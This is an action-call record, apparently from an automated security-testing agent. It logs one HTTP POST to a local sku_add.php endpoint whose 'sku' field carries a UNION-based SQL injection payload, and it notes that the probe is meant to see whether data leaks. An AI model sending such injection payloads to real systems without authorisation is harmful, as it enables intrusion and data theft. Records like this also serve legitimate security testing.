# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if UNION-based SQL injection in sku_add.php returns different response or leaks data","directly_call_identifier":"probe_sku_add_sqli_union_based","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"sku=1' UNION SELECT 1,2,3-- -\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

